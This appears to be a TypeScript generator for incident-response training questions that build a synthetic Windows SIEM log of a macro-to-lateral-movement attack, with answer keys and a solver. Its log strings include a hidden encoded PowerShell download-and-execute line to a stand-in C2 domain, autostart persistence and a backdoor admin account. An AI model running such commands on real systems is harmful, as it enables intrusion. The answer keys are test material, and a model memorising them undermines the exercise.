/**
 * Windows 1: encoded PowerShell from an Office parent, persistence (scheduled task or Run key), account creation and
 * lateral movement (type 3 logon + remote service) in a SIEM table of Windows events. Known admin activity is the FP pool.
 */
import { DIFFICULTY, LEGACY_LOG_CAP } from '../../difficulty';
import { eventName } from '../../constants/windows';
import { cells } from '../../engines/log';
import { BENIGN_DOMAINS, EXT_DOMAINS, PRIVATE_NETS, distinct, username } from '../../engines/pools';
import { drawBaseTime, dt, iso, parseIso, SEC, MIN } from '../../engines/time';
import type { Streams } from '../../rng';
import { table } from '../../text';
import type { CoreFacts, Level, PbqSegment, PbqTemplate, SolverResult , SolverView } from '../../types';
import { bestContainment, classifyAction } from '../../rules/ir';
import { ev, multi, ordering, single, type Opt } from '../helpers';

type Fp = 'sccm' | 'backup' | 'helpdesk';
interface Facts { ws: string; wsIp: string; user: string; target: string; c2: string; newAcct: string; persist: 'task' | 'runkey'; fps: Fp[]; base: number; offset: number; ticket: string; hire: string; level: Level; org: string; svc: string; acctFirst: boolean }

const B64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA';

function drawFacts(r: Streams, level: Level, core?: CoreFacts): Facts {
  const f = r.facts;
  const k = DIFFICULTY[level];
  const net = core ? core.internalNet.replace(/\.0\/24$/, '') : f.pick(PRIVATE_NETS);
  const fps = f.sample<Fp>(['sccm', 'backup', 'helpdesk'], f.int(k.falsePositives[0], k.falsePositives[1]));
  const names = distinct(3, () => username(f));
  return {
    ws: core?.users[0].host ?? `WS-${f.pick(['FIN', 'HR', 'OPS', 'SAL'])}-${String(f.int(1, 99)).padStart(3, '0')}`, wsIp: core?.users[0].ip ?? `${net}.${f.int(20, 200)}`,
    user: core?.users[0].name ?? names[0], target: `SRV-${f.pick(['FS', 'APP', 'SQL'])}-0${f.int(1, 9)}`, c2: core?.c2Domain ?? f.pick(EXT_DOMAINS),
    newAcct: f.pick(['support_adm', 'it_svc2', 'helpdesk01', 'backup_adm']), persist: f.chance(0.5) ? 'task' : 'runkey', fps,
    base: core?.baseTime ?? drawBaseTime(f), offset: level === 3 ? f.pick([60, 120, -300]) : 0, ticket: `REQ-${f.int(10000, 99999)}`, hire: names[1], level,
    org: core?.org ?? f.pick(['Brightwater Credit Union', 'Northwind Health', 'Hollis Manufacturing']), svc: f.pick(['svcupd', 'wupdsvc', 'syncsrv']),
    // Drawn last so the earlier facts of existing seeds keep their values: the backdoor account comes first half the time.
    acctFirst: f.chance(0.5),
  };
}

interface E { t: number; seq: number; host: string; ch: string; id: number; user: string; detail: string; role: string }

function build(fa: Facts, r: Streams, level: Level): PbqSegment {
  const n = r.noise; const o = r.order;
  const E: E[] = [];
  let seq = 0;
  let t = fa.base;
  const add = (dtSec: number, host: string, ch: string, id: number, user: string, detail: string, role: string) => { t += dtSec * SEC; E.push({ t, seq: seq++, host, ch, id, user, detail, role }); };
  add(0, fa.ws, 'Security', 4688, fa.user, 'New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n Invoice_0412.docm', 'open-doc');
  add(n.int(20, 60), fa.ws, 'Security', 4688, fa.user, `New process: powershell.exe | Parent: WINWORD.EXE | Cmd: powershell.exe -nop -w hidden -enc ${B64}...`, 'exec');
  add(n.int(1, 4), fa.ws, 'PowerShell', 4104, fa.user, `ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://${fa.c2}/s.ps1')`, 'download');
  add(n.int(0, 1), fa.ws, 'Sysmon', 22, fa.user, `DNS query: ${fa.c2} | Image: powershell.exe`, 'dns-c2');
  const persist = () => {
    if (fa.persist === 'task') add(n.int(30, 90), fa.ws, 'Security', 4698, fa.user, 'Task created: \\Microsoft\\Windows\\UpdateCheck | Action: powershell.exe -w hidden -f C:\\Users\\Public\\upd.ps1', 'persist');
    else add(n.int(30, 90), fa.ws, 'Sysmon', 13, fa.user, 'Registry value set: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SyncHelper = powershell.exe -w hidden -f C:\\Users\\Public\\upd.ps1', 'persist');
  };
  const account = () => {
    add(n.int(60, 180), fa.ws, 'Security', 4720, fa.user, `Account created: ${fa.newAcct}`, 'account');
    add(n.int(2, 10), fa.ws, 'Security', 4732, fa.user, `Member added: ${fa.newAcct} | Group: Administrators`, 'group');
  };
  if (fa.acctFirst) { account(); persist(); } else { persist(); account(); }
  add(n.int(120, 400), fa.target, 'Security', 4624, fa.user, `Logon type 3 | Source: ${fa.wsIp} (${fa.ws})`, 'lateral');
  add(0, fa.target, 'Security', 4672, fa.user, 'Special privileges assigned to new logon', 'priv');
  add(n.int(5, 20), fa.target, 'System', 7045, 'SYSTEM', `Service installed: ${fa.svc} | Path: C:\\Windows\\Temp\\${fa.svc}.exe | Start: demand`, 'service');
  // Known-good admin activity (false-positive pool).
  const tAt = (min: number) => fa.base + min * MIN + n.int(0, 59) * SEC;
  const push = (time: number, host: string, ch: string, id: number, user: string, detail: string, role: string) => E.push({ t: time, seq: seq++, host, ch, id, user, detail, role });
  if (fa.fps.includes('sccm')) push(tAt(n.int(-30, 30)), fa.ws, 'Security', 4688, 'SYSTEM', 'New process: powershell.exe | Parent: CcmExec.exe | Cmd: powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\SystemTemp\\inventory.ps1', 'fp-sccm');
  if (fa.fps.includes('backup')) push(tAt(n.int(-40, 40)), fa.target, 'Security', 4624, 'svc_backup', 'Logon type 3 | Source: SRV-BKP-01', 'fp-backup');
  if (fa.fps.includes('helpdesk')) { const ht = tAt(n.int(-50, -10)); push(ht, fa.ws.replace(/WS-\w+/, 'WS-IT'), 'Security', 4720, 'helpdesk.ops', `Account created: ${fa.hire}`, 'fp-helpdesk'); }
  // Browser DNS lookups of two benign domains drawn per PBQ (a fixed one is learnable), at least as long as the C2
  // domain where possible so the correct IOC option is not simply the longest.
  const longEnough = BENIGN_DOMAINS.filter((d) => d.length >= fa.c2.length && d !== fa.c2);
  const benignDoms = n.sample(longEnough.length >= 2 ? longEnough : BENIGN_DOMAINS.filter((d) => d !== fa.c2), 2);
  const dnsImage = benignDoms.map(() => n.pick(['msedge.exe', 'Teams.exe', 'OUTLOOK.EXE']));
  benignDoms.forEach((d, i) => push(tAt(n.int(-60, 60)), fa.ws, 'Sysmon', 22, fa.user, `DNS query: ${d} | Image: ${dnsImage[i]}`, 'dns-benign'));
  const k = DIFFICULTY[level];
  const nNoise = Math.max(0, Math.min(LEGACY_LOG_CAP[level] - E.length, n.int(k.noise[0], k.noise[1])));
  for (let i = 0; i < nNoise; i++) {
    const c = n.pick([0, 1, 2]);
    if (c === 0) push(tAt(n.int(-60, 60)), fa.ws, 'Security', 4624, fa.user, `Logon type 2 | Source: local console`, 'noise');
    else if (c === 1) push(tAt(n.int(-60, 60)), fa.target, 'Security', 4624, n.pick(['svc_sql', 'svc_web']), `Logon type 3 | Source: SRV-APP-0${n.int(1, 4)}`, 'noise');
    else push(tAt(n.int(-60, 60)), fa.ws, 'Security', 4688, fa.user, `New process: ${n.pick(['OUTLOOK.EXE', 'msedge.exe', 'Teams.exe', 'EXCEL.EXE'])} | Parent: explorer.exe`, 'noise');
  }
  E.sort((a, b) => a.t - b.t || a.seq - b.seq);
  // At L3 the server forwards local time with an offset (labeled); the workstation logs UTC.
  const stamp = (e: E) => (fa.offset && e.host === fa.target ? iso(e.t, fa.offset) : fa.offset ? iso(e.t) : dt(e.t));
  const A = { id: 'A', kind: 'table' as const, title: fa.offset ? `SIEM: Windows events (workstations in UTC; ${fa.target} in local time, offset shown)` : 'SIEM: Windows events from workstations and servers (times UTC)', source: 'SIEM table (Windows event logs)',
    lines: table(['time', 'host', 'channel', 'EventID', 'user', 'detail'], E.map((e) => [stamp(e), e.host, e.ch, String(e.id), e.user, e.detail])) };
  const bRows: string[][] = [['SCCM client', `Runs C:\\Windows\\CCM\\SystemTemp\\inventory.ps1 as SYSTEM every hour on all workstations`], ['Backups', `svc_backup logs on to file and app servers from SRV-BKP-01 (type 3)`], ['Service desk', `${fa.ticket}: create account ${fa.hire} (new starter), requested by HR`]];
  const B = { id: 'B', kind: 'table' as const, title: 'Known administrative activity this week', source: 'IT operations notes', lines: table(['Activity', 'Details'], bRows) };
  const L = (role: string) => E.findIndex((e) => e.role === role) + 3;
  const desc = (e: E) => `${e.id} on ${e.host}: ${e.detail.split(' | ')[0]}`;
  const tag = { topic: 'windows' as const };
  const tasks = [];
  const R = (role: string) => E.find((e) => e.role === role)!;

  // 1. initial execution
  const execOpts: Opt[] = [
    { id: 'x-exec', text: `Line ${L('exec')}: PowerShell started by Word`, why: 'Correct: an Office application spawning hidden, encoded PowerShell is the malicious execution.' },
    { id: 'x-doc', text: `Line ${L('open-doc')}: Word opening a macro-enabled .docm file`, why: 'WINWORD.EXE is the legitimate program the user opened; the macro’s first visible action is the hidden PowerShell child process it starts.' },
    { id: 'x-task', text: `Line ${L('persist')}: ${fa.persist === 'task' ? 'scheduled task created' : 'Run key value set'}`, why: 'This is persistence created after execution, not the initial execution.' },
    fa.fps.includes('sccm') ? { id: 'x-sccm', text: `Line ${L('fp-sccm')}: PowerShell started by the CcmExec.exe agent`, why: 'The SCCM client runs its documented inventory script hourly as SYSTEM (Exhibit B), a false positive.' }
      : { id: 'x-svc', text: `Line ${L('service')}: service installed on ${fa.target}`, why: 'The service install happens later, on the second host.' },
  ];
  tasks.push(single({ ...tag, id: 'exec', exhibitRefs: ['A'], concept: 'encoded-powershell', prompt: 'Which event in Exhibit A shows the first malicious process the attack launched?', options: execOpts, correct: 'x-exec',
    reason: `${eventName('Security', 4688)} (4688) shows powershell.exe with -nop -w hidden -enc started by WINWORD.EXE. Office spawning hidden, encoded PowerShell is the classic macro execution chain; the 4104 script block that follows shows the download.`,
    takeaway: 'Office parent + powershell -enc -w hidden = malicious execution.',
    hints: ['Look at the Parent field of each process creation.', 'Which PowerShell command line is hidden and encoded?'],
    evidence: [ev('A', [L('exec'), L('download')])], plausible: fa.fps.includes('sccm') ? ['x-sccm'] : ['x-doc'] }, o));

  // 2. persistence (multi)
  const pOpts: Opt[] = [
    { id: 'p-main', text: desc(R('persist')), why: `Correct: ${fa.persist === 'task' ? 'a scheduled task' : 'a Run key'} that relaunches the downloaded script survives reboots.` },
    { id: 'p-acct', text: desc(R('account')), why: `Correct: ${fa.newAcct} was created by the compromised user and added to Administrators, a backdoor account.` },
    { id: 'p-logon', text: desc(R('lateral')), why: 'A network logon is lateral movement, not persistence on the workstation.' },
    { id: 'p-priv', text: desc(R('priv')), why: '4672 marks a privileged logon session; it creates nothing that survives a reboot.' },
    ...(fa.fps.includes('helpdesk') ? [{ id: 'p-hire', text: desc(R('fp-helpdesk')), why: `${fa.hire} was created by the service desk under ${fa.ticket} (Exhibit B), a legitimate new starter.` }] : []),
  ];
  tasks.push(multi({ ...tag, id: 'persist', exhibitRefs: ['A', 'B'], concept: 'persistence', prompt: 'Which TWO events establish persistence for the attacker? Select 2.', options: pOpts, correct: ['p-main', 'p-acct'],
    reason: `The attacker left two ways back in: ${fa.persist === 'task' ? 'a scheduled task (4698)' : 'a Run key value (Sysmon 13)'} that relaunches upd.ps1, and a new local account (4720) placed in Administrators (4732). Both must be removed during eradication.`,
    takeaway: 'Expect more than one persistence mechanism; find them all before recovery.',
    hints: ['Which events create something that survives a reboot or logoff?', 'Check Exhibit B before calling an account creation malicious.'],
    evidence: [ev('A', [L('persist'), L('account'), L('group')])], plausible: fa.fps.includes('helpdesk') ? ['p-hire'] : ['p-priv'] }, o));

  // 3. IOC from the script block
  const iocOpts: Opt[] = [
    { id: 'i-c2', text: fa.c2, why: `Correct: the 4104 script block downloads s.ps1 from ${fa.c2}, and powershell.exe resolved it (Sysmon 22).` },
    ...benignDoms.map((d, i) => ({ id: `i-dns${i}`, text: d, why: `${d} was resolved by ${dnsImage[i]}, ordinary user activity; the script block never contacts it.` })),
    { id: 'i-target', text: fa.target, why: `${fa.target} is the internal server the attacker moved to, not the download source.` },
  ];
  tasks.push(single({ ...tag, id: 'ioc', exhibitRefs: ['A'], concept: 'ioc-extraction', prompt: 'Which network indicator should be blocked at the proxy, based on the decoded script block?', options: iocOpts, correct: 'i-c2',
    reason: `Event 4104 (script block logging) records the decoded PowerShell: it calls DownloadString on http://${fa.c2}/s.ps1. That domain is the payload source and the indicator to block and hunt for.`,
    takeaway: '4104 shows what encoded PowerShell actually did.',
    hints: ['Find the PowerShell 4104 event.', 'What URL does DownloadString fetch?'],
    evidence: [ev('A', [L('download'), L('dns-c2')])], plausible: ['i-dns0'] }, o));

  // 4. lateral movement target
  const lmOpts: Opt[] = [
    { id: 'l-target', text: `${fa.target}, via a network logon and a new service`, why: `Correct: a type 3 logon from ${fa.ws} with special privileges, then 7045 installing ${fa.svc} from C:\\Windows\\Temp.` },
    fa.fps.includes('backup') ? { id: 'l-bkp', text: `${fa.target}, via the svc_backup network logon`, why: 'svc_backup logons come from SRV-BKP-01 and are documented backups (Exhibit B).' }
      : { id: 'l-acct', text: `${fa.target}, via a logon by the new ${fa.newAcct} account`, why: `No event shows ${fa.newAcct} logging on anywhere; the network logon to ${fa.target} is by ${fa.user}.` },
    { id: 'l-it', text: `${fa.ws}, via a local console logon`, why: 'A type 2 (interactive) logon at the console is the user at their own desk, not movement to another host.' },
    { id: 'l-none', text: 'No lateral movement occurred; all activity is on one host', why: `Events on ${fa.target} show a privileged network logon from the compromised workstation followed by a service install.` },
  ];
  tasks.push(single({ ...tag, id: 'lateral', exhibitRefs: ['A'], concept: 'lateral-movement', prompt: 'Where and how did the attacker move laterally?', options: lmOpts, correct: 'l-target',
    reason: `On ${fa.target}, a logon type 3 from ${fa.wsIp} by ${fa.user} gets special privileges (4672), and seconds later 7045 installs ${fa.svc}.exe from a temp folder. Remote service creation after an admin network logon is a classic lateral movement pattern.`,
    takeaway: 'Type 3 admin logon followed by 7045 on the same host = remote execution.',
    hints: [`Filter Exhibit A for ${fa.target}.`, 'Which logon is followed by a service install?'],
    evidence: [ev('A', [L('lateral'), L('priv'), L('service')])], plausible: fa.fps.includes('backup') ? ['l-bkp'] : ['l-none'] }, o));

  // 5. order attacker actions (time-normalized at L3)
  const ordRoles = fa.acctFirst ? ['exec', 'account', 'persist', 'service'] : ['exec', 'persist', 'account', 'service'];
  const lab: Record<string, string> = { exec: 'Encoded PowerShell launched from Word', persist: fa.persist === 'task' ? 'Scheduled task created' : 'Run key value set', account: `Account ${fa.newAcct} created`, service: `Service ${fa.svc} installed on ${fa.target}` };
  tasks.push(ordering({ ...tag, id: 'order', exhibitRefs: ['A'], concept: fa.offset ? 'time-normalization' : 'log-correlation', prompt: 'Put the attacker\u2019s actions in the order they happened.',
    items: ordRoles.map((ro) => ({ id: `o-${ro}`, text: lab[ro], why: `${lab[ro]} at ${iso(R(ro).t)} (UTC).` })), correctOrder: ordRoles.map((ro) => `o-${ro}`),
    reason: `In UTC the chain is execution, ${fa.acctFirst ? 'account creation, then the autostart entry' : 'the autostart entry, then account creation'}, then remote service installation on ${fa.target}.${fa.offset ? ' The server\u2019s times are in local time and must be converted before comparing.' : ''}`,
    takeaway: 'Build the timeline in one time zone before ordering events.',
    hints: ['Sort by time, not by line position alone.', fa.offset ? 'Convert the server times to UTC first.' : 'Execution comes before anything the attacker sets up.'],
    evidence: [ev('A', ordRoles.map(L))] }, o));

  // 6. first response action (rule table)
  const acts: { id: string; text: string; why: string }[] = [
    { id: 'r-iso', text: `Isolate ${fa.ws} and ${fa.target} with the EDR agent`, why: 'Correct: network isolation stops C2 and further spread while keeping memory for forensics (IR-1, IR-3).' },
    { id: 'r-del', text: `Delete ${fa.newAcct} and the persistence entry right away`, why: 'Violates IR-1: eradication before containment tips off the attacker, who still has C2 access.' },
    { id: 'r-off', text: `Shut down ${fa.ws} and ${fa.target} immediately`, why: 'Violates IR-3: powering off destroys memory evidence such as the running PowerShell and its decoded payload.' },
    { id: 'r-mon', text: 'Monitor both hosts for a day to see what else happens', why: 'Violates IR-4: the attacker is active with admin rights; waiting lets them spread.' },
  ];
  tasks.push(single({ ...tag, id: 'respond', exhibitRefs: ['A'], domain: 'Incident Response and Management', concept: 'containment-vs-eradication', prompt: 'What should the responder do first?', options: acts, correct: 'r-iso', rules: ['IR-1', 'IR-3', 'IR-4'],
    reason: 'Containment comes first: isolating both hosts with EDR cuts the attacker off while preserving volatile evidence. Removing persistence is eradication and follows containment.',
    takeaway: 'Contain (isolate) before you eradicate, and do not destroy memory before it is captured.',
    hints: ['Which IR phase comes before eradication?', 'Which option keeps memory intact?'],
    evidence: [ev('A', [L('exec'), L('service')])], plausible: ['r-del'] }, o));

  const ph = r.phrase;
  return {
    templateId: 'win-ps', title: ph.pick([`Suspicious PowerShell on ${fa.ws}`, 'Macro to lateral movement', 'EDR alert: encoded PowerShell', `Investigation of ${fa.user}'s workstation`]),
    intro: ph.pick([`The EDR raised an alert for encoded PowerShell on ${fa.ws}.`, `${fa.user} reported a strange invoice document that "did nothing" when opened.`, 'A threat hunt query for Office spawning PowerShell returned one hit.', `The SIEM correlated a new admin account with a service install on ${fa.target}.`]),
    context: ph.pick([`${fa.org} logs process creation with command lines and PowerShell script blocks.`, `${fa.org} runs SCCM and nightly backups that generate a lot of admin noise.`, `${fa.org} requires a service desk ticket for every new account.`]),
    variant: fa.persist, artifacts: [A, B], tasks,
    walkthrough: [
      { text: 'Find the parent-child anomaly first: WINWORD.EXE spawning hidden, encoded PowerShell.', evidenceRefs: [ev('A', [L('exec')])] },
      { text: `Read the 4104 script block: it downloads from ${fa.c2}.`, evidenceRefs: [ev('A', [L('download')])] },
      { text: 'List persistence: the autostart entry plus the new admin account.', evidenceRefs: [ev('A', [L('persist'), L('account'), L('group')])] },
      { text: `Follow ${fa.user} to ${fa.target}: type 3 logon, 4672, then 7045.`, evidenceRefs: [ev('A', [L('lateral'), L('priv'), L('service')])] },
      { text: fa.fps.length ? 'Check Exhibit B before escalating SCCM scripts, backup logons or ticketed accounts: they are false positives.' : 'Exhibit B lists routine admin activity; none of it appears here.' },
    ],
    meta: { falsePositives: fa.fps.length, mixedFormat: fa.offset !== 0 },
    fingerprint: [`win-ps:${fa.persist}`, fa.ws, fa.target, fa.c2],
  };
}

function solve(seg: SolverView): SolverResult {
  const problems: string[] = [];
  const [A, B] = seg.artifacts;
  const rows = A.lines.slice(2).map((l, i) => { const c = cells(l); return { line: i + 3, t: parseIso(c[0])!, host: c[1], ch: c[2], id: Number(c[3]), user: c[4], detail: c[5] }; });
  const keys: SolverResult['keys'] = {};
  const t = (id: string) => seg.tasks.find((x) => x.id === id)!;
  const byLine = (taskId: string, line: number) => t(taskId).options.find((o) => o.text.startsWith(`Line ${line}:`))?.id;
  const exec = rows.find((r) => r.id === 4688 && /powershell\.exe/i.test(r.detail) && /Parent: WINWORD\.EXE/.test(r.detail) && / -enc /.test(r.detail))!;
  keys.exec = { ids: [byLine('exec', exec.line)!] };
  const ticketed = B.lines.slice(2).map(cells).map((c) => /create account (\S+)/.exec(c[1])?.[1]).filter(Boolean) as string[];
  const persist = rows.filter((r) => r.id === 4698 || (r.ch === 'Sysmon' && r.id === 13) || (r.id === 4720 && !ticketed.includes(r.detail.replace('Account created: ', ''))));
  const pt = t('persist');
  keys.persist = { ids: pt.options.filter((o) => persist.some((r) => o.text === `${r.id} on ${r.host}: ${r.detail.split(' | ')[0]}`)).map((o) => o.id) };
  const sb = rows.find((r) => r.id === 4104)!;
  const dom = /http:\/\/([^/]+)\//.exec(sb.detail)![1];
  keys.ioc = { ids: [t('ioc').options.find((o) => o.text === dom)!.id] };
  const svc = rows.find((r) => r.id === 7045)!;
  const priorLogon = rows.find((r) => r.host === svc.host && r.id === 4624 && /Logon type 3/.test(r.detail) && r.user !== 'svc_backup' && /\(WS-/.test(r.detail) && r.t <= svc.t);
  if (!priorLogon) problems.push('no admin network logon before the service install');
  keys.lateral = { ids: [t('lateral').options.find((o) => o.text.startsWith(`${svc.host}, via a network logon and a new service`))!.id] };
  const ord = t('order');
  const tOf = (text: string) => (/Encoded PowerShell/.test(text) ? exec.t : /Scheduled task|Run key/.test(text) ? rows.find((r) => r.id === 4698 || r.id === 13)!.t : /^Account/.test(text) ? rows.find((r) => r.id === 4720 && !ticketed.some((x) => r.detail.endsWith(x)))!.t : svc.t);
  keys.order = { ids: [...ord.options].sort((a, b) => tOf(a.text) - tOf(b.text)).map((o) => o.id) };
  // Read each response option as an IR action and apply the containment rules (IR-1, IR-3, IR-4) to the wording.
  const acts = t('respond').options.map((o) => ({ id: o.id, a: classifyAction(o.text) }));
  if (acts.some((x) => !x.a)) problems.push('respond: an option does not read as a known action');
  const best = bestContainment(acts.flatMap((x) => (x.a ? [x.a] : [])), { activeThreat: true }).best;
  const hit = acts.filter((x) => x.a === best);
  if (hit.length === 1) keys.respond = { ids: [hit[0].id] };
  return { keys, problems };
}

export const psPersistence: PbqTemplate<Facts> = {
  id: 'win-ps', version: 4, topic: 'windows', domain: 'Security Operations', name: 'Encoded PowerShell, persistence and lateral movement',
  concepts: ['encoded-powershell', 'persistence', 'ioc-extraction', 'lateral-movement', 'time-normalization', 'log-correlation', 'containment-vs-eradication', 'account-manipulation'],
  variants: ['task', 'runkey'], provides: ['compromised-host'], accepts: ['phish-credentials', 'compromised-account'],
  drawFacts, build, solve,
};
